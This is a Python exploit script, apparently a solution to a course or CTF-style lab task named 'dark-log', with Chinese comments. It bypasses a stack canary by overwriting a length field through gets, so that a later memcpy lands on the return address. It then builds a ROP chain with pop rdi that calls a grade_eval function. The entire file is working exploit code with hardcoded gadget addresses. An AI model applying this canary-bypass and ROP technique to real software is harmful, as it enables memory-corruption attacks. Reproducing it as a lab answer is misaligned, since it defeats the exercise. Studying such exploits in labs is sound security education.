#!/usr/bin/env python3
"""任务四：绕过 Stack Protector（Canary）—— dark-log

结构体布局（input 的栈帧）：
    [rbp-0x120] expression[128]
    [rbp-0x0a0] logMsg[128]
    [rbp-0x020] len
    [rbp-0x018] pad[8]
    [rbp-0x008] canary
    [rbp]       saved rbp
    [rbp+0x008] return address

关键：gets 只写到 len 字段为止（偏移 0x100..0x103），**不碰 canary**。
把 len 改成 0xa8，input() 里的 memcpy(logMsg + len, expression, 128)
的目标就变成 rbp+8 —— 正好跳过 canary，直接写返回地址。
"""
import struct
import sys


def p64(value):
    return struct.pack("<Q", value)


RET = 0x4018A4          # ret（栈对齐用）
POP_RDI = 0x4018A3      # pop rdi ; ret
GRADE_EVAL = 0x401677   # grade_eval(4)
LEN = 0xA8              # 让 memcpy 目标落在 rbp+8

# 这 128 字节会被 memcpy 到 rbp+8 起的位置
chain = p64(RET)
chain += p64(POP_RDI)
chain += p64(4)
chain += p64(GRADE_EVAL)
chain += p64(0)

payload = chain.ljust(0x100, b"B")        # 补到 len 字段
payload += struct.pack("<i", LEN)          # 覆盖 len（0x100..0x103）
payload += b"\n"

sys.stdout.buffer.write(payload)
